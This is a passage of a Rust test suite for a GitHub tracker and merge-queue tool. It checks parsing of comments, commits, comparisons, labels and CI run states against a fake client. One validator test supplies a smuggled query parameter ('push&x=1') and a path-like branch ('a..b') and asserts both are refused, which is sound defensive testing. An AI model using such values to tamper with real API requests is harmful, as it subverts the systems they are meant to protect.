                judge_claimed_approval(&issue, READY, &stranger, &names(&["tom"])),
                approved(LABELED, "tom")
            );
        }
    }
}

#[cfg(test)]
#[cfg(not(macos_check))]
mod council {
    use super::typed_comments;
    use crate::factory::council::Comment;
    use crate::factory::github::{Answer, FakeTracker};

    fn read(answer: &str) -> Result<Vec<Comment>, crate::factory::github::TrackerError> {
        let gh = FakeTracker::new();
        gh.on(
            [
                "api",
                "repos/rawphp/softfac/issues/12/comments?per_page=100",
                "--paginate",
            ],
            Answer::ok(answer),
        );
        typed_comments(&gh, "rawphp/softfac", 12)
    }

    #[test]
    fn every_page_gives_the_authors_login_its_type_and_the_time_in_milliseconds() {
        let read = read(
            r#"[{"id":1,"user":{"login":"tom","type":"User"},"created_at":"2026-10-04T10:00:01Z","body":"settle c1: known"}][{"id":2,"user":{"login":"app[bot]","type":"Bot"},"created_at":"1970-01-01T00:00:02Z","body":null},{"id":3,"user":null,"created_at":"1970-01-01T00:00:03Z","body":"gone"}]"#,
        )
        .unwrap();
        assert_eq!(
            read,
            [
                Comment {
                    author: Some("tom".into()),
                    typename: "User".into(),
                    at_ms: 1_791_108_001_000,
                    body: "settle c1: known".into(),
                },
                Comment {
                    author: Some("app[bot]".into()),
                    typename: "Bot".into(),
                    at_ms: 2_000,
                    body: String::new(),
                },
                Comment {
                    author: None,
                    typename: String::new(),
                    at_ms: 3_000,
                    body: "gone".into(),
                },
            ]
        );
    }

    #[test]
    fn a_comment_without_a_type_or_with_a_time_that_is_no_utc_second_is_an_error() {
        for row in [
            r#"[{"user":{"login":"tom"},"created_at":"2026-10-04T10:00:01Z","body":"x"}]"#,
            r#"[{"user":{"login":"tom","type":"User"},"created_at":"yesterday","body":"x"}]"#,
            r#"[{"user":{"login":"tom","type":"User"},"created_at":"2026-13-41T10:00:01Z","body":"x"}]"#,
            r#"[{"user":{"login":"tom","type":"User"},"created_at":"1969-12-31T23:59:59Z","body":"x"}]"#,
            r#"[{"user":{"login":"tom","type":"User"},"body":"x"}]"#,
        ] {
            read(row).unwrap_err();
        }
    }
}

#[cfg(test)]
#[cfg(not(macos_check))]
mod merge_queue {
    use super::super::Tracker;
    use super::super::fake::FakeTracker;
    use super::super::gh::Answer;
    use super::*;

    const REPO: &str = "rawphp/softfac";
    const SHA: &str = "ba5eba5eba5eba5eba5eba5eba5eba5eba5eba5e";
    const HEAD: &str = "4ead4ead4ead4ead4ead4ead4ead4ead4ead4ead";
    const TREE: &str = "7ee07ee07ee07ee07ee07ee07ee07ee07ee07ee0";
    const RUN_URL: &str = "https://github.com/rawphp/softfac/actions/runs/";

    fn is_kind<T: std::fmt::Debug>(answer: Result<T, TrackerError>, wanted: OtherKind) -> bool {
        matches!(answer, Err(TrackerError::Other { kind, .. }) if kind == wanted)
    }

    #[test]
    fn a_commit_is_read_as_its_tree_and_its_parents() {
        let gh = FakeTracker::answering([Answer::ok(format!(
            r#"{{"sha":"{SHA}","tree":"{TREE}","parents":["{HEAD}"]}}"#
        ))]);
        assert_eq!(
            gh.commit_shape(REPO, SHA),
            Ok(CommitShape {
                tree: TREE.into(),
                parents: vec![HEAD.into()],
            })
        );
        assert_eq!(
            gh.calls(),
            [[
                "api",
                &format!("repos/rawphp/softfac/git/commits/{SHA}"),
                "--jq",
                "{sha, tree: .tree.sha, parents: [.parents[].sha]}",
            ]]
        );
    }

    #[test]
    fn a_commit_of_another_id_or_without_full_ids_is_no_answer() {
        for row in [
            format!(r#"{{"sha":"{HEAD}","tree":"{TREE}","parents":[]}}"#),
            format!(r#"{{"sha":"{SHA}","tree":"7ee0","parents":[]}}"#),
            format!(r#"{{"sha":"{SHA}","tree":"{TREE}","parents":["ba5e"]}}"#),
            format!(r#"{{"sha":"{SHA}","tree":null,"parents":[]}}"#),
        ] {
            let gh = FakeTracker::answering([Answer::ok(row.clone())]);
            assert!(
                is_kind(gh.commit_shape(REPO, SHA), OtherKind::Parse),
                "{row}"
            );
        }
    }

    #[test]
    fn the_links_in_a_tree_are_read_as_their_paths_in_one_call() {
        let gh = FakeTracker::answering([Answer::ok(
            r#"{"truncated":false,"links":["src/link","vendor/lib"]}"#,
        )]);
        assert_eq!(
            gh.tree_links(REPO, SHA),
            Ok(Some(BTreeSet::from([
                "src/link".to_owned(),
                "vendor/lib".to_owned()
            ])))
        );
        assert_eq!(
            gh.calls(),
            [[
                "api",
                &format!("repos/rawphp/softfac/git/trees/{SHA}?recursive=1"),
                "--jq",
                r#"{truncated, links: [.tree[] | select(.mode == "120000" or .mode == "160000") | .path]}"#,
            ]]
        );
    }

    #[test]
    fn a_tree_github_cut_short_does_not_say_which_links_it_holds() {
        let gh = FakeTracker::answering([Answer::ok(r#"{"truncated":true,"links":["a"]}"#)]);
        assert_eq!(gh.tree_links(REPO, SHA), Ok(None));
        for row in [r#"{"links":[]}"#, r#"{"truncated":false}"#, "[]"] {
            let gh = FakeTracker::answering([Answer::ok(row)]);
            assert!(is_kind(gh.tree_links(REPO, SHA), OtherKind::Parse), "{row}");
        }
    }

    fn compared(merge_base: &str, files: serde_json::Value) -> Answer {
        Answer::ok(serde_json::json!({"merge_base": merge_base, "files": files}).to_string())
    }

    fn many(count: usize) -> serde_json::Value {
        (0..count)
            .map(|n| serde_json::json!({"filename": format!("f{n}"), "status": "added"}))
            .collect()
    }

    #[test]
    fn a_comparison_lists_each_file_with_its_old_and_new_path_and_status() {
        let gh = FakeTracker::answering([compared(
            SHA,
            serde_json::json!([
                {"filename": "new.rs", "previous_filename": "old.rs", "status": "renamed"},
                {"filename": "gone.rs", "previous_filename": null, "status": "removed"},
            ]),
        )]);
        let file = |filename: &str, previous: Option<&str>, status: &str| ComparedFile {
            filename: filename.into(),
            previous_filename: previous.map(str::to_owned),
            status: status.into(),
        };
        assert_eq!(
            gh.compare_commits(REPO, SHA, HEAD),
            Ok(Comparison {
                files: vec![
                    file("new.rs", Some("old.rs"), "renamed"),
                    file("gone.rs", None, "removed"),
                ],
                complete: true,
                holds_base: true,
            })
        );
        assert_eq!(
            gh.calls(),
            [[
                "api",
                &format!("repos/rawphp/softfac/compare/{SHA}...{HEAD}"),
                "--jq",
                "{merge_base: .merge_base_commit.sha, files: [.files | .[] | {filename, previous_filename, status}]}",
            ]]
        );
    }

    #[test]
    fn a_comparison_at_githubs_limit_or_from_another_base_is_not_whole() {
        for (merge_base, count, complete) in [
            (SHA, 0, true),
            (SHA, 299, true),
            (SHA, 300, false),
            (SHA, 301, false),
            (TREE, 1, false),
        ] {
            let gh = FakeTracker::answering([compared(merge_base, many(count))]);
            let read = gh.compare_commits(REPO, SHA, HEAD).unwrap();
            assert_eq!((read.files.len(), read.complete), (count, complete));
        }
    }

    #[test]
    fn a_comparison_says_whether_the_head_holds_the_base_however_many_files_it_lists() {
        for (merge_base, count, holds_base) in [
            (SHA, 0, true),
            (SHA, 300, true),
            (SHA, 301, true),
            (TREE, 0, false),
            (TREE, 1, false),
        ] {
            let gh = FakeTracker::answering([compared(merge_base, many(count))]);
            let read = gh.compare_commits(REPO, SHA, HEAD).unwrap();
            assert_eq!((read.files.len(), read.holds_base), (count, holds_base));
        }
    }

    #[test]
    fn a_heads_own_check_reads_as_a_candidates_check() {
        for (state, conclusion, read) in [
            (CheckState::Passed, "success", RefCheckState::Passed),
            (CheckState::Pending, "in_progress", RefCheckState::Pending),
            (CheckState::Missing, "", RefCheckState::Missing),
            (CheckState::Failed, "failure", RefCheckState::Failed),
            (CheckState::Failed, "cancelled", RefCheckState::Interrupted),
            (CheckState::Failed, "timed_out", RefCheckState::Interrupted),
        ] {
            let page = Some("https://github.com/rawphp/softfac/actions/runs/7".to_owned());
            let check = CheckStatus {
                name: "linux".into(),
                state,
                conclusion: conclusion.into(),
                url: page.clone(),
            };
            assert_eq!(
                RefCheck::from(check),
                RefCheck {
                    name: "linux".into(),
                    state: read,
                    conclusion: conclusion.into(),
                    run: page,
                }
            );
        }
    }

    #[test]
    fn a_file_without_a_path_a_status_or_its_old_name_is_no_comparison() {
        for file in [
            serde_json::json!({"filename": "", "status": "added"}),
            serde_json::json!({"filename": "a", "status": ""}),
            serde_json::json!({"filename": "a"}),
            serde_json::json!({"filename": "a", "status": "renamed"}),
            serde_json::json!({"filename": "a", "previous_filename": "", "status": "renamed"}),
        ] {
            let gh = FakeTracker::answering([compared(SHA, serde_json::json!([file]))]);
            assert!(
                is_kind(gh.compare_commits(REPO, SHA, HEAD), OtherKind::Parse),
                "{file}"
            );
        }
    }

    #[test]
    fn a_label_on_a_pull_request_is_found_whatever_its_case_and_page() {
        for (answer, held) in [
            (r#"["bug"]["Queue:Out"]"#, true),
            (r#"["bug","queue:outer"]"#, false),
            ("[]", false),
        ] {
            let gh = FakeTracker::answering([Answer::ok(answer)]);
            assert_eq!(
                gh.has_pull_label(REPO, 12, "queue:out"),
                Ok(held),
                "{answer}"
            );
            assert_eq!(
                gh.calls(),
                [[
                    "api",
                    "repos/rawphp/softfac/issues/12/labels?per_page=100",
                    "--paginate",
                    "--jq",
                    "[.[].name]",
                ]]
            );
        }
    }

    #[test]
    fn the_queues_branches_are_listed_from_every_page_and_no_other_branch() {
        let gh = FakeTracker::answering([Answer::ok(concat!(
            r#"["refs/heads/foundry-queue/12-1","refs/heads/foundry-queue-notes/a"]"#,
            r#"["refs/heads/foundry-queue-build/12-2-tip","refs/heads/foundry-queue/a/b"]"#
        ))]);
        assert_eq!(
            gh.queue_refs(REPO).unwrap(),
            ["foundry-queue/12-1", "foundry-queue-build/12-2-tip"]
        );
        assert_eq!(
            gh.calls(),
            [[
                "api",
                "repos/rawphp/softfac/git/matching-refs/heads/foundry-queue?per_page=100",
                "--paginate",
                "--jq",
                "[.[].ref]",
            ]]
        );
    }

    #[test]
    fn an_id_that_is_not_full_is_refused_before_any_read() {
        let gh = FakeTracker::new();
        for id in ["main", "ba5eba5", ""] {
            assert!(is_kind(
                gh.commit_shape(REPO, id),
                OtherKind::InvalidArgument
            ));
            assert!(is_kind(gh.tree_links(REPO, id), OtherKind::InvalidArgument));
            assert!(is_kind(
                gh.compare_commits(REPO, id, SHA),
                OtherKind::InvalidArgument
            ));
            assert!(is_kind(
                gh.compare_commits(REPO, SHA, id),
                OtherKind::InvalidArgument
            ));
            assert!(is_kind(
                gh.ref_checks(REPO, id, "push", "main", &names(&["check"])),
                OtherKind::InvalidArgument
            ));
        }
        for (event, branch) in [
            ("", "main"),
            ("push&x=1", "main"),
            ("push", ""),
            ("push", "a..b"),
        ] {
            assert!(is_kind(
                gh.ref_checks(REPO, SHA, event, branch, &names(&["check"])),
                OtherKind::InvalidArgument
            ));
        }
        assert!(is_kind(
            gh.has_pull_label(REPO, 12, ""),
            OtherKind::InvalidArgument
        ));
        assert_eq!(gh.calls(), Vec::<Vec<String>>::new());
    }

    fn names(names: &[&str]) -> Vec<String> {
        names.iter().map(|&name| name.to_owned()).collect()
    }

    fn run(id: u64, workflow: u64, status: &str) -> serde_json::Value {
        serde_json::json!({
            "id": id, "workflow_id": workflow, "event": "push", "head_sha": SHA,
            "head_branch": "main", "same_repo": true, "status": status,
            "html_url": format!("{RUN_URL}{id}"),
        })
    }

    fn with(mut run: serde_json::Value, key: &str, value: serde_json::Value) -> serde_json::Value {
        run[key] = value;
        run
    }

    fn rows(rows: Vec<serde_json::Value>) -> Answer {
        Answer::ok(serde_json::Value::Array(rows).to_string())
    }

    fn job(name: &str, status: &str, conclusion: Option<&str>) -> serde_json::Value {
        serde_json::json!({"name": name, "status": status, "conclusion": conclusion})
    }

    fn standing(answers: Vec<Answer>) -> (RefCheckState, String, Option<String>) {
        let gh = FakeTracker::answering(answers);
        let mut read = gh
            .ref_checks(REPO, SHA, "push", "main", &names(&["check"]))
            .unwrap();
        assert_eq!(read.len(), 1);
        let check = read.remove(0);
        assert_eq!(check.name, "check");
        (
            check.state,
            check.conclusion,
            check
                .run
                .map(|url| url.strip_prefix(RUN_URL).unwrap().to_owned()),
        )
    }

    #[test]
    fn the_checks_of_a_ref_are_read_by_its_runs_and_then_their_jobs() {
        let gh = FakeTracker::answering([
            rows(vec![run(7, 1, "completed")]),
            rows(vec![
                job("check", "completed", Some("success")),
                job("lint", "completed", Some("failure")),
            ]),
        ]);
        let read = gh
            .ref_checks(REPO, SHA, "push", "foundry-queue/a+b", &names(&["check"]))
            .unwrap();
        assert_eq!(read[0].state, RefCheckState::NoRun);
        assert_eq!(gh.calls().len(), 1);
        assert_eq!(
            gh.calls()[0][1],
            format!(
                "repos/rawphp/softfac/actions/runs?head_sha={SHA}&event=push&branch=foundry-queue/a%2Bb&per_page=100"
            )
        );

        let gh = FakeTracker::answering([
            rows(vec![run(7, 1, "completed")]),
            rows(vec![
                job("check", "completed", Some("success")),
                job("lint", "completed", Some("failure")),
            ]),
        ]);
        let link = || Some(format!("{RUN_URL}7"));
        assert_eq!(
            gh.ref_checks(REPO, SHA, "push", "main", &names(&["lint", "check"])),
            Ok(vec![
                RefCheck {
                    name: "lint".into(),
                    state: RefCheckState::Failed,
                    conclusion: "failure".into(),
                    run: link(),
                },
                RefCheck {
                    name: "check".into(),
                    state: RefCheckState::Passed,
                    conclusion: "success".into(),
                    run: link(),
                },
            ])
        );
        assert_eq!(
            gh.calls(),
            [
                vec![
                    "api".to_owned(),
                    format!(
                        "repos/rawphp/softfac/actions/runs?head_sha={SHA}&event=push&branch=main&per_page=100"
                    ),
                    "--paginate".into(),
                    "--jq".into(),
                    "[.workflow_runs[] | {id, workflow_id, event, head_sha, head_branch, status, html_url, same_repo: (.head_repository.full_name == .repository.full_name)}]".into(),
                ],
                vec![
                    "api".to_owned(),
                    "repos/rawphp/softfac/actions/runs/7/jobs?filter=latest&per_page=100".into(),
                    "--paginate".into(),
                    "--jq".into(),
                    "[.jobs[] | {name, status, conclusion}]".into(),
                ],
            ]
        );
    }

    #[test]
    fn each_word_github_gives_a_job_has_its_own_state() {
        use RefCheckState::{Failed, Interrupted, Missing, Passed, Pending};
        for (status, conclusion, state) in [
            ("completed", Some("success"), Passed),
            ("completed", Some("failure"), Failed),
            ("completed", Some("neutral"), Failed),
            ("completed", Some("action_required"), Failed),
            ("completed", None, Failed),
            ("completed", Some("skipped"), Missing),
            ("completed", Some("cancelled"), Interrupted),
            ("completed", Some("timed_out"), Interrupted),
            ("queued", None, Pending),
            ("in_progress", None, Pending),
        ] {
            let read = standing(vec![
                rows(vec![run(7, 1, "completed")]),
                rows(vec![job("check", status, conclusion)]),
            ]);
            let said = conclusion.unwrap_or(status).to_owned();
            assert_eq!(
                read,
                (state, said, Some("7".into())),
                "{status} {conclusion:?}"
            );
        }
    }

    #[test]
    fn a_check_missing_from_a_completed_run_is_told_from_one_not_there_yet_and_from_no_run() {
        let other = || rows(vec![job("lint", "completed", Some("success"))]);
        assert_eq!(
            standing(vec![rows(vec![run(7, 1, "completed")]), other()]),
            (RefCheckState::Missing, String::new(), Some("7".into()))
        );
        assert_eq!(
            standing(vec![rows(vec![run(7, 1, "in_progress")]), other()]),
            (
                RefCheckState::Pending,
                "in_progress".into(),
                Some("7".into())
            )
        );
        assert_eq!(
            standing(vec![rows(vec![])]),
            (RefCheckState::NoRun, String::new(), None)
        );
        assert_eq!(
            standing(vec![
                rows(vec![run(7, 1, "completed"), run(8, 2, "queued")]),
                other(),
                rows(vec![]),
            ]),
            (RefCheckState::Pending, "queued".into(), Some("8".into()))
        );
    }

    #[test]
    fn a_run_on_another_ref_event_commit_or_repo_never_counts() {
        for (key, value) in [
            ("head_branch", serde_json::json!("foundry-queue/2256-1")),
            ("head_branch", serde_json::json!(null)),
            ("event", serde_json::json!("pull_request")),
            ("head_sha", serde_json::json!(HEAD)),
            ("same_repo", serde_json::json!(false)),
        ] {
            assert_eq!(
                standing(vec![rows(vec![with(
                    run(9, 1, "completed"),
                    key,
                    value.clone()
                )])]),
                (RefCheckState::NoRun, String::new(), None),
                "{key} {value}"
            );
        }
    }

    #[test]
    fn the_newest_run_of_a_workflow_decides_wherever_github_lists_it() {
        for listed in [[7, 9], [9, 7]] {
            let runs = listed.map(|id| run(id, 1, "completed")).to_vec();
            let gh = FakeTracker::answering([
                rows(runs),
                rows(vec![job("check", "completed", Some("success"))]),
            ]);
            let read = gh
                .ref_checks(REPO, SHA, "push", "main", &names(&["check"]))
                .unwrap();
            assert_eq!(read[0].run, Some(format!("{RUN_URL}9")));
            assert_eq!(gh.calls().len(), 2);
            assert!(gh.calls()[1][1].contains("/runs/9/jobs"));
        }
    }

    #[test]
    fn a_name_two_workflows_run_is_as_good_as_its_worst_run_but_a_skipped_one_says_nothing() {
        use RefCheckState::{Failed, Interrupted, Passed, Pending};
        let jobs =
            |status: &str, conclusion: Option<&str>| rows(vec![job("check", status, conclusion)]);
        for (one, two, state) in [
            (Some("success"), Some("failure"), Failed),
            (Some("cancelled"), Some("failure"), Failed),
            (Some("success"), Some("cancelled"), Interrupted),
            (Some("success"), None, Pending),
            (Some("cancelled"), None, Interrupted),
            (Some("skipped"), Some("success"), Passed),
            (Some("skipped"), None, Pending),
        ] {
            let word = |conclusion: Option<&str>| {
                jobs(
                    if conclusion.is_some() {
                        "completed"
                    } else {
                        "queued"
                    },
                    conclusion,
                )
            };
            for (first, second) in [(one, two), (two, one)] {
                let read = standing(vec![
                    rows(vec![run(7, 1, "completed"), run(8, 2, "completed")]),
                    word(first),
                    word(second),
                ]);
                assert_eq!(read.0, state, "{first:?} {second:?}");
            }
        }
    }

    #[test]
    fn a_passed_check_does_not_wait_for_a_run_that_does_not_name_it() {
        let read = standing(vec![
            rows(vec![run(7, 1, "completed"), run(8, 2, "in_progress")]),
            rows(vec![job("check", "completed", Some("success"))]),
            rows(vec![job("deploy", "in_progress", None)]),
        ]);
        assert_eq!(read.0, RefCheckState::Passed);
    }

    #[test]
    fn a_skipped_check_waits_for_a_run_that_does_not_name_it_yet() {
        let skipped = || rows(vec![job("check", "completed", Some("skipped"))]);
        let unnamed = || rows(vec![job("deploy", "in_progress", None)]);
        let pending = (
            RefCheckState::Pending,
            "in_progress".to_owned(),
            Some("8".to_owned()),
        );
        for (skips, waits, jobs) in [
            (1, 2, [skipped(), unnamed()]),
            (2, 1, [unnamed(), skipped()]),
        ] {
            let done = run(7, skips, "completed");
            let going = run(8, waits, "in_progress");
            for listed in [vec![done.clone(), going.clone()], vec![going, done]] {
                let [first, second] = jobs.clone();
                assert_eq!(standing(vec![rows(listed), first, second]), pending);
            }
        }
    }

    #[test]
    fn a_link_that_does_not_point_at_github_is_not_passed_on() {
        let read = standing(vec![
            rows(vec![with(
                run(7, 1, "completed"),
                "html_url",
                serde_json::json!("https://example.com/7"),
            )]),
            rows(vec![job("check", "completed", Some("success"))]),
        ]);
        assert_eq!(read, (RefCheckState::Passed, "success".into(), None));
    }

    #[test]
    fn a_run_whose_jobs_cannot_be_read_is_an_error_and_never_a_state() {
        let gh = FakeTracker::answering([
            rows(vec![run(7, 1, "completed")]),
            Answer::fail(1, "gh: Server Error (HTTP 502)"),
        ]);
        gh.ref_checks(REPO, SHA, "push", "main", &names(&["check"]))
            .unwrap_err();
    }
}
